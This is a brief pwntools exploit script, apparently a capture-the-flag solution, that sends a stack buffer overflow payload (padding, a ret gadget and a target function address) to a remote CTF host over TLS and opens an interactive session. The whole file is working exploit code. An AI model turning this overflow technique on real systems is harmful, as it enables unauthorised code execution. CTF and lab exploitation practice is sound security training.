from pwn import*
p_hui=23
ret=0x401016
fun=0x401186
payload=b"A"*p_hui+p64(ret)+p64(fun)
print("payload的长度=",len(payload))
p=remote("238488c7135f5218fba21941.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="238488c7135f5218fba21941.tcp-ctf2.dasctf.com")
p.sendline(payload)
p.interactive()
